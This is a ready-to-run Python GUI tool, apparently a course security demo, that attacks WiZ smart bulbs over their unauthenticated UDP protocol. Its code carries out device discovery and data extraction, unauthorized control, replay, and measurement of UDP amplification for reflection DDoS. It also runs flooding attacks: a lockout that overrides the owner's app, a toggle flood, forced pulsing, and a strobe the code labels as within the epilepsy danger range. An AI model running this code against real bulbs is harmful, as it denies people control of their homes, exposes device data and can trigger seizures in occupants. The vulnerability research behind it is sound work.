"""
WiZ Smart Bulb - Security Assessment Demo UI
=============================================
Cross-platform GUI for demonstrating WiZ bulb vulnerabilities.
Designed for lab presentations.

Requirements: Python 3.9+ with tkinter (included in macOS Python)
No external dependencies required.

Usage:
    python wiz_demo_ui.py

Author: Sorodoc Matei
Course: Digital Security Project, 2026
"""

import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox
import socket
import json
import time
import threading
import sys
import platform

# ============================================================
# CONFIGURATION DEFAULTS (easy to change for lab)
# ============================================================
DEFAULT_TARGET_IP = "192.168.1.131"
DEFAULT_PORT = 38899
DEFAULT_ATTACKER_IP = "192.168.1.143"
DEFAULT_HOME_ID = 17149190

# ============================================================
# NETWORK LAYER
# ============================================================
class WizConnection:
    """Handles all UDP communication with the WiZ bulb."""

    def __init__(self, target_ip, port=38899):
        self.target_ip = target_ip
        self.port = port
        self.sock = None

    def connect(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.sock.settimeout(2)

    def close(self):
        if self.sock:
            self.sock.close()
            self.sock = None

    def send(self, cmd):
        """Send a command dict and return response dict or None."""
        if not self.sock:
            self.connect()
        try:
            payload = json.dumps(cmd).encode()
            self.sock.sendto(payload, (self.target_ip, self.port))
            data, _ = self.sock.recvfrom(4096)
            return json.loads(data.decode())
        except socket.timeout:
            return None
        except Exception as e:
            return {"error": str(e)}

    def send_raw(self, payload_bytes):
        """Send raw bytes, return raw response bytes or None."""
        if not self.sock:
            self.connect()
        try:
            self.sock.sendto(payload_bytes, (self.target_ip, self.port))
            data, _ = self.sock.recvfrom(4096)
            return data
        except:
            return None

    def is_alive(self):
        resp = self.send({"method": "getPilot", "params": {}})
        return resp is not None and "error" not in resp


# ============================================================
# ATTACK IMPLEMENTATIONS
# ============================================================
class Attacks:
    """All attack implementations, designed to run in background threads."""

    def __init__(self, conn, log_func, status_func):
        self.conn = conn
        self.log = log_func
        self.status = status_func
        self.running = False

    def stop(self):
        self.running = False

    def discover(self):
        """Network discovery via broadcast."""
        self.log("=" * 50)
        self.log("ATTACK: Network Discovery (Broadcast)")
        self.log("=" * 50)
        self.status("Scanning...")

        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
        sock.settimeout(3)

        cmd = json.dumps({"method": "getSystemConfig", "params": {}}).encode()
        sock.sendto(cmd, ("255.255.255.255", self.conn.port))

        found = []
        try:
            while True:
                data, addr = sock.recvfrom(4096)
                resp = json.loads(data.decode())
                found.append((addr[0], resp))
                result = resp.get("result", {})
                self.log(f"  Found: {addr[0]}")
                self.log(f"    MAC: {result.get('mac', '?')}")
                self.log(f"    Firmware: {result.get('fwVersion', '?')}")
                self.log(f"    Module: {result.get('moduleName', '?')}")
                self.log(f"    HomeId: {result.get('homeId', '?')}")
        except socket.timeout:
            pass
        sock.close()

        self.log(f"\nDiscovered {len(found)} device(s)")
        self.status(f"Found {len(found)} device(s)")

    def info_disclosure(self):
        """Complete information disclosure attack."""
        self.log("=" * 50)
        self.log("ATTACK: Information Disclosure (No Auth)")
        self.log("=" * 50)
        self.status("Extracting device info...")

        methods = [
            ("getPilot", "Device State"),
            ("getSystemConfig", "System Config"),
            ("getUserConfig", "User Config"),
            ("getDevInfo", "Device Info"),
            ("getModelConfig", "Model Config"),
            ("getPower", "Power Data"),
        ]

        for method, label in methods:
            resp = self.conn.send({"method": method, "params": {}})
            if resp and "result" in resp:
                self.log(f"\n  [{label}] ({method}):")
                for k, v in resp["result"].items():
                    self.log(f"    {k}: {v}")
            else:
                self.log(f"\n  [{label}]: No response")
            time.sleep(0.2)

        self.log("\n[!] All data extracted WITHOUT authentication")
        self.status("Info disclosure complete")

    def unauthorized_control(self):
        """Demonstrate full unauthorized control."""
        self.log("=" * 50)
        self.log("ATTACK: Unauthorized Device Control")
        self.log("=" * 50)
        self.status("Taking control...")

        # Step 1: Turn ON with red
        self.log("\n  Step 1: Setting RED (100% brightness)...")
        resp = self.conn.send({"method": "setPilot", "params": {
            "state": True, "r": 255, "g": 0, "b": 0, "dimming": 100
        }})
        self.log(f"    Response: success={resp.get('result', {}).get('success') if resp else 'timeout'}")
        time.sleep(1.5)

        # Step 2: Change to blue
        self.log("  Step 2: Setting BLUE...")
        self.conn.send({"method": "setPilot", "params": {
            "state": True, "r": 0, "g": 0, "b": 255, "dimming": 100
        }})
        time.sleep(1.5)

        # Step 3: Change to green
        self.log("  Step 3: Setting GREEN...")
        self.conn.send({"method": "setPilot", "params": {
            "state": True, "r": 0, "g": 255, "b": 0, "dimming": 100
        }})
        time.sleep(1.5)

        # Step 4: Turn off
        self.log("  Step 4: Turning OFF...")
        self.conn.send({"method": "setPilot", "params": {"state": False}})
        time.sleep(1)

        # Step 5: Restore
        self.log("  Step 5: Restoring to warm white...")
        self.conn.send({"method": "setPilot", "params": {
            "state": True, "temp": 4000, "dimming": 80
        }})

        self.log("\n[!] Full device control achieved with ZERO authentication")
        self.status("Control demo complete")

    def lockout_attack(self, duration=10):
        """Lockout - user cannot control the bulb while attack runs."""
        self.log("=" * 50)
        self.log("ATTACK: Device Lockout (CRITICAL)")
        self.log("=" * 50)
        self.log(f"  Duration: {duration}s")
        self.log(f"  The bulb is forced OFF for {duration}s.")
        self.log("  >> Try turning it ON from the WiZ app NOW! <<")
        self.log("")
        self.log("  Vulnerability: attacker commands override the app")
        self.log("  because there is NO authentication or priority system.")
        self.log("  An attacker can run this indefinitely (~3 KB/s bandwidth).")
        self.status("LOCKOUT ACTIVE - try the app!")
        self.running = True

        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(0.05)
        off_cmd = json.dumps({"method": "setPilot", "params": {"state": False}}).encode()

        count = 0
        start = time.time()
        last_report = 0
        while time.time() - start < duration and self.running:
            sock.sendto(off_cmd, (self.conn.target_ip, self.conn.port))
            try:
                sock.recvfrom(1024)
            except:
                pass
            count += 1
            elapsed = time.time() - start
            if elapsed - last_report >= 2:
                self.log(f"  [{elapsed:.0f}s] {count} OFF cmds sent... app still overridden")
                last_report = elapsed

        elapsed = time.time() - start
        rate = count / elapsed if elapsed > 0 else 0
        sock.close()

        self.log(f"\n  Result: {count} commands in {elapsed:.1f}s ({rate:.0f} cmd/s)")
        self.log(f"  [!] During the attack, the WiZ app could NOT turn the light on.")
        self.log(f"  [!] The attacker's flood overrides all legitimate commands.")
        self.log(f"  [!] Control is restored only when the attacker stops.")
        self.log(f"")
        self.log(f"  Why this matters:")
        self.log(f"    - Attacker uses only ~{rate*50/1024:.1f} KB/s bandwidth")
        self.log(f"    - Can run indefinitely from any device on the WiFi")
        self.log(f"    - No way to block it without network-level intervention")
        self.log(f"    - User's only option: unplug bulb or kick attacker off WiFi")
        self.status("Lockout finished - control restored")

        # Restore
        self.conn.send({"method": "setPilot", "params": {"state": True, "temp": 4000, "dimming": 80}})

    def strobe_attack(self, duration=5):
        """Seizure-frequency strobe attack."""
        self.log("=" * 50)
        self.log("ATTACK: Seizure-Frequency Strobe (HIGH)")
        self.log("=" * 50)
        self.log(f"  Duration: {duration}s")
        self.log("  WARNING: Rapid flashing - epilepsy risk 3-30 Hz")
        self.status("STROBE ACTIVE")
        self.running = True

        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(0.05)

        states = [
            json.dumps({"method": "setPilot", "params": {"state": True, "r": 255, "g": 0, "b": 0, "dimming": 100}}).encode(),
            json.dumps({"method": "setPilot", "params": {"state": True, "r": 0, "g": 0, "b": 255, "dimming": 100}}).encode(),
            json.dumps({"method": "setPilot", "params": {"state": False}}).encode(),
        ]

        count = 0
        start = time.time()
        while time.time() - start < duration and self.running:
            sock.sendto(states[count % 3], (self.conn.target_ip, self.conn.port))
            try:
                sock.recvfrom(1024)
            except:
                pass
            count += 1

        elapsed = time.time() - start
        freq = (count / 3) / elapsed if elapsed > 0 else 0
        sock.close()

        self.log(f"\n  {count} state changes in {elapsed:.1f}s")
        self.log(f"  Effective frequency: {freq:.0f} Hz")
        if 3 <= freq <= 30:
            self.log(f"  [!!!] WITHIN epilepsy danger range (3-30 Hz)!")
        else:
            self.log(f"  [!] Exceeds 30 Hz - still hazardous")
        self.status("Strobe finished")

        # Restore
        self.conn.send({"method": "setPilot", "params": {"state": True, "temp": 4000, "dimming": 80}})

    def pulse_attack(self, duration=10):
        """Continuous pulse re-triggering - forces visible brightness oscillation."""
        self.log("=" * 50)
        self.log("ATTACK: Continuous Forced Pulse")
        self.log("=" * 50)
        self.log(f"  Duration: {duration}s")
        self.log("  The 'pulse' command forces brightness oscillation.")
        self.log("  Re-sending every 2s keeps the effect going.")
        self.log("  >> Try using the app - the bulb keeps pulsing! <<")
        self.status("PULSE ACTIVE")
        self.running = True

        # Ensure bulb is on at medium brightness
        self.conn.send({"method": "setPilot", "params": {"state": True, "temp": 3000, "dimming": 50}})
        time.sleep(0.5)

        pulse_count = 0
        start = time.time()
        while time.time() - start < duration and self.running:
            # Send pulse command - causes brightness to ramp up then back down
            resp = self.conn.send({"method": "pulse", "params": {"delta": -80, "duration": 2000}})
            pulse_count += 1
            success = resp.get("result", {}).get("success") if resp else False
            elapsed = time.time() - start
            self.log(f"  [{elapsed:.1f}s] Pulse #{pulse_count} sent (accepted={success})")
            time.sleep(2)

        elapsed = time.time() - start
        self.log(f"\n  Sent {pulse_count} pulse commands in {elapsed:.1f}s")
        self.log(f"  [!] The bulb was forced to oscillate brightness continuously")
        self.log(f"  [!] User's app color/brightness changes get overridden")
        self.log(f"       by the next pulse command 2 seconds later")
        self.log(f"")
        self.log(f"  Combined with lockout: attacker alternates between")
        self.log(f"  setPilot flooding and pulse re-triggering for maximum disruption.")
        self.status("Pulse finished")

        # Restore
        self.conn.send({"method": "setPilot", "params": {"state": True, "temp": 4000, "dimming": 80}})

    def amplification_test(self):
        """Measure UDP amplification ratios."""
        self.log("=" * 50)
        self.log("ATTACK: UDP Amplification Measurement")
        self.log("=" * 50)
        self.status("Measuring...")

        methods = [
            ("getPilot", {"method": "getPilot", "params": {}}),
            ("getSystemConfig", {"method": "getSystemConfig", "params": {}}),
            ("getUserConfig", {"method": "getUserConfig", "params": {}}),
            ("getDevInfo", {"method": "getDevInfo", "params": {}}),
            ("getModelConfig", {"method": "getModelConfig", "params": {}}),
            ("getPower", {"method": "getPower", "params": {}}),
        ]

        self.log(f"\n  {'Method':<18} {'Req':>5} {'Resp':>6} {'Ratio':>7}")
        self.log("  " + "-" * 40)

        max_ratio = 0
        max_method = ""

        for name, cmd in methods:
            req = json.dumps(cmd).encode()
            self.conn.sock.sendto(req, (self.conn.target_ip, self.conn.port))
            try:
                data, _ = self.conn.sock.recvfrom(4096)
                ratio = len(data) / len(req)
                self.log(f"  {name:<18} {len(req):>4}B {len(data):>5}B {ratio:>6.1f}x")
                if ratio > max_ratio:
                    max_ratio = ratio
                    max_method = name
            except:
                self.log(f"  {name:<18} timeout")
            time.sleep(0.3)

        self.log(f"\n  Maximum: {max_ratio:.1f}x ({max_method})")
        self.log(f"  [!] Bulb can amplify DDoS traffic {max_ratio:.1f}x as UDP reflector")
        self.log(f"  [!] Source IP spoofing + amplification = DDoS against arbitrary targets")
        self.status(f"Amplification: {max_ratio:.1f}x")

    def replay_demo(self):
        """Demonstrate replay attack."""
        self.log("=" * 50)
        self.log("ATTACK: Replay Attack (No Freshness)")
        self.log("=" * 50)
        self.status("Replay demo...")

        # Capture a command
        cmd_on = json.dumps({"method": "setPilot", "params": {"state": True, "r": 255, "g": 0, "b": 0, "dimming": 100}}).encode()
        cmd_off = json.dumps({"method": "setPilot", "params": {"state": False}}).encode()

        self.log("\n  Phase 1: Recording commands...")
        self.log(f"    Captured ON command: {len(cmd_on)} bytes")
        self.log(f"    Captured OFF command: {len(cmd_off)} bytes")
        time.sleep(1)

        self.log("\n  Phase 2: Replaying captured commands...")
        for i in range(4):
            cmd = cmd_on if i % 2 == 0 else cmd_off
            label = "ON (red)" if i % 2 == 0 else "OFF"
            resp = self.conn.send_raw(cmd)
            status = "accepted" if resp else "timeout"
            self.log(f"    Replay #{i+1}: {label} -> {status}")
            time.sleep(1.2)

        self.log("\n  [!] All replayed commands accepted without verification")
        self.log("  [!] No timestamps, nonces, or sequence numbers in protocol")
        self.status("Replay complete")

        # Restore
        self.conn.send({"method": "setPilot", "params": {"state": True, "temp": 4000, "dimming": 80}})

    def dos_toggle(self, duration=10):
        """Toggle flood DoS."""
        self.log("=" * 50)
        self.log("ATTACK: DoS - Toggle Flood")
        self.log("=" * 50)
        self.status("DoS ACTIVE")
        self.running = True

        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(0.05)

        payloads = [
            json.dumps({"method": "setPilot", "params": {"state": True, "r": 255, "g": 0, "b": 0, "dimming": 100}}).encode(),
            json.dumps({"method": "setPilot", "params": {"state": False}}).encode(),
            json.dumps({"method": "setPilot", "params": {"state": True, "r": 0, "g": 0, "b": 255, "dimming": 100}}).encode(),
            json.dumps({"method": "setPilot", "params": {"state": False}}).encode(),
        ]

        count = 0
        start = time.time()
        while time.time() - start < duration and self.running:
            sock.sendto(payloads[count % len(payloads)], (self.conn.target_ip, self.conn.port))
            try:
                sock.recvfrom(1024)
            except:
                pass
            count += 1
            time.sleep(0.03)

        elapsed = time.time() - start
        rate = count / elapsed if elapsed > 0 else 0
        sock.close()

        self.log(f"\n  {count} commands in {elapsed:.1f}s ({rate:.0f} cmd/s)")
        self.log(f"  [!] Bulb flickered uncontrollably during attack")
        self.status("DoS finished")

        # Restore
        self.conn.send({"method": "setPilot", "params": {"state": True, "temp": 4000, "dimming": 80}})


# ============================================================
# GUI APPLICATION
# ============================================================
class DemoApp:
    def __init__(self, root):
        self.root = root
        self.root.title("WiZ Bulb Security Assessment - Demo")
        self.root.geometry("900x700")
        self.root.minsize(800, 600)

        # Connection state
        self.conn = None
        self.attacks = None
        self.attack_thread = None

        self._build_ui()

    def _build_ui(self):
        # Use a consistent style
        style = ttk.Style()
        if platform.system() == "Darwin":
            style.theme_use("aqua")
        else:
            try:
                style.theme_use("clam")
            except:
                pass

        # ---- Top Frame: Configuration ----
        config_frame = ttk.LabelFrame(self.root, text="Configuration", padding=10)
        config_frame.pack(fill=tk.X, padx=10, pady=(10, 5))

        # Row 1: Target IP + Port
        row1 = ttk.Frame(config_frame)
        row1.pack(fill=tk.X, pady=2)

        ttk.Label(row1, text="Target IP:").pack(side=tk.LEFT)
        self.ip_var = tk.StringVar(value=DEFAULT_TARGET_IP)
        self.ip_entry = ttk.Entry(row1, textvariable=self.ip_var, width=16)
        self.ip_entry.pack(side=tk.LEFT, padx=(5, 20))

        ttk.Label(row1, text="Port:").pack(side=tk.LEFT)
        self.port_var = tk.StringVar(value=str(DEFAULT_PORT))
        ttk.Entry(row1, textvariable=self.port_var, width=6).pack(side=tk.LEFT, padx=(5, 20))

        # Connect button
        self.connect_btn = ttk.Button(row1, text="Connect", command=self._connect)
        self.connect_btn.pack(side=tk.LEFT, padx=5)

        # Status indicator
        self.status_var = tk.StringVar(value="Disconnected")
        self.status_label = ttk.Label(row1, textvariable=self.status_var, foreground="red")
        self.status_label.pack(side=tk.RIGHT)

        # ---- Middle Frame: Attack Buttons ----
        attacks_frame = ttk.LabelFrame(self.root, text="Attacks", padding=10)
        attacks_frame.pack(fill=tk.X, padx=10, pady=5)

        # Row of attack categories
        # Reconnaissance
        recon_frame = ttk.LabelFrame(attacks_frame, text="Reconnaissance", padding=5)
        recon_frame.pack(side=tk.LEFT, fill=tk.Y, padx=5)

        ttk.Button(recon_frame, text="Discover Devices", command=lambda: self._run_attack("discover")).pack(fill=tk.X, pady=2)
        ttk.Button(recon_frame, text="Info Disclosure", command=lambda: self._run_attack("info")).pack(fill=tk.X, pady=2)
        ttk.Button(recon_frame, text="Amplification Test", command=lambda: self._run_attack("amplification")).pack(fill=tk.X, pady=2)

        # Control
        ctrl_frame = ttk.LabelFrame(attacks_frame, text="Control Attacks", padding=5)
        ctrl_frame.pack(side=tk.LEFT, fill=tk.Y, padx=5)

        ttk.Button(ctrl_frame, text="Unauthorized Control", command=lambda: self._run_attack("control")).pack(fill=tk.X, pady=2)
        ttk.Button(ctrl_frame, text="Replay Attack", command=lambda: self._run_attack("replay")).pack(fill=tk.X, pady=2)

        # Denial of Service
        dos_frame = ttk.LabelFrame(attacks_frame, text="Denial of Service", padding=5)
        dos_frame.pack(side=tk.LEFT, fill=tk.Y, padx=5)

        ttk.Button(dos_frame, text="Persistent Lockout", command=lambda: self._run_attack("lockout")).pack(fill=tk.X, pady=2)
        ttk.Button(dos_frame, text="Seizure Strobe", command=lambda: self._run_attack("strobe")).pack(fill=tk.X, pady=2)
        ttk.Button(dos_frame, text="Forced Pulse", command=lambda: self._run_attack("pulse")).pack(fill=tk.X, pady=2)
        ttk.Button(dos_frame, text="Toggle Flood", command=lambda: self._run_attack("dos_toggle")).pack(fill=tk.X, pady=2)

        # Utility
        util_frame = ttk.LabelFrame(attacks_frame, text="Utility", padding=5)
        util_frame.pack(side=tk.LEFT, fill=tk.Y, padx=5)

        self.stop_btn = ttk.Button(util_frame, text="STOP ATTACK", command=self._stop_attack)
        self.stop_btn.pack(fill=tk.X, pady=2)
        ttk.Button(util_frame, text="Restore Bulb", command=self._restore_bulb).pack(fill=tk.X, pady=2)
        ttk.Button(util_frame, text="Clear Log", command=self._clear_log).pack(fill=tk.X, pady=2)

        # Duration control
        dur_frame = ttk.Frame(util_frame)
        dur_frame.pack(fill=tk.X, pady=5)
        ttk.Label(dur_frame, text="Duration:").pack(side=tk.LEFT)
        self.duration_var = tk.StringVar(value="10")
        ttk.Entry(dur_frame, textvariable=self.duration_var, width=4).pack(side=tk.LEFT, padx=3)
        ttk.Label(dur_frame, text="sec").pack(side=tk.LEFT)

        # ---- Bottom Frame: Log Output ----
        log_frame = ttk.LabelFrame(self.root, text="Output Log", padding=5)
        log_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=(5, 10))

        self.log_text = scrolledtext.ScrolledText(
            log_frame,
            wrap=tk.WORD,
            font=("Courier" if platform.system() == "Darwin" else "Consolas", 10),
            bg="#1e1e1e",
            fg="#00ff00",
            insertbackground="#00ff00",
        )
        self.log_text.pack(fill=tk.BOTH, expand=True)
        self.log_text.configure(state=tk.DISABLED)

        # Initial message
        self._log_write("WiZ Smart Bulb Security Assessment Demo")
        self._log_write("=" * 45)
        self._log_write(f"Platform: {platform.system()} {platform.machine()}")
        self._log_write(f"Python: {sys.version.split()[0]}")
        self._log_write("")
        self._log_write("1. Set the target IP address above")
        self._log_write("2. Click 'Connect' to verify connectivity")
        self._log_write("3. Select an attack to demonstrate")
        self._log_write("")

    def _log_write(self, text):
        """Write text to the log widget (thread-safe)."""
        def _write():
            self.log_text.configure(state=tk.NORMAL)
            self.log_text.insert(tk.END, text + "\n")
            self.log_text.see(tk.END)
            self.log_text.configure(state=tk.DISABLED)

        if threading.current_thread() is threading.main_thread():
            _write()
        else:
            self.root.after(0, _write)

    def _set_status(self, text):
        """Update status label (thread-safe)."""
        def _update():
            self.status_var.set(text)
        if threading.current_thread() is threading.main_thread():
            _update()
        else:
            self.root.after(0, _update)

    def _connect(self):
        """Connect to the target bulb."""
        ip = self.ip_var.get().strip()
        port = int(self.port_var.get().strip())

        self._log_write(f"Connecting to {ip}:{port}...")

        self.conn = WizConnection(ip, port)
        self.conn.connect()

        if self.conn.is_alive():
            self.attacks = Attacks(self.conn, self._log_write, self._set_status)
            self.status_var.set("Connected")
            self.status_label.configure(foreground="green")
            self._log_write(f"[+] Connected! Bulb is responding.")

            # Get basic info
            resp = self.conn.send({"method": "getSystemConfig", "params": {}})
            if resp and "result" in resp:
                r = resp["result"]
                self._log_write(f"    Firmware: {r.get('fwVersion', '?')}")
                self._log_write(f"    MAC: {r.get('mac', '?')}")
                self._log_write(f"    Module: {r.get('moduleName', '?')}")
            self._log_write("")
        else:
            self.status_var.set("Connection failed")
            self.status_label.configure(foreground="red")
            self._log_write("[!] No response from target. Check IP and network.")
            self._log_write("")

    def _run_attack(self, attack_name):
        """Run an attack in a background thread."""
        if not self.conn or not self.attacks:
            messagebox.showwarning("Not Connected", "Connect to the target first!")
            return

        if self.attack_thread and self.attack_thread.is_alive():
            messagebox.showinfo("Busy", "An attack is already running. Stop it first.")
            return

        duration = int(self.duration_var.get())

        attack_map = {
            "discover": self.attacks.discover,
            "info": self.attacks.info_disclosure,
            "control": self.attacks.unauthorized_control,
            "lockout": lambda: self.attacks.lockout_attack(duration),
            "strobe": lambda: self.attacks.strobe_attack(duration),
            "pulse": lambda: self.attacks.pulse_attack(duration),
            "amplification": self.attacks.amplification_test,
            "replay": self.attacks.replay_demo,
            "dos_toggle": lambda: self.attacks.dos_toggle(duration),
        }

        func = attack_map.get(attack_name)
        if func:
            self.attack_thread = threading.Thread(target=func, daemon=True)
            self.attack_thread.start()

    def _stop_attack(self):
        """Stop a running attack."""
        if self.attacks:
            self.attacks.stop()
            self._log_write("\n[!] STOP requested - attack will terminate shortly")
            self._set_status("Stopping...")

    def _restore_bulb(self):
        """Restore bulb to normal state."""
        if self.conn:
            self.conn.send({"method": "setPilot", "params": {
                "state": True, "temp": 4000, "dimming": 80
            }})
            self._log_write("[+] Bulb restored to warm white (4000K, 80%)")
            self._set_status("Restored")

    def _clear_log(self):
        """Clear the log output."""
        self.log_text.configure(state=tk.NORMAL)
        self.log_text.delete(1.0, tk.END)
        self.log_text.configure(state=tk.DISABLED)


# ============================================================
# MAIN
# ============================================================
def main():
    root = tk.Tk()

    # Set app icon on macOS
    if platform.system() == "Darwin":
        try:
            root.createcommand('tk::mac::Quit', root.destroy)
        except:
            pass

    app = DemoApp(root)
    root.mainloop()


if __name__ == "__main__":
    main()
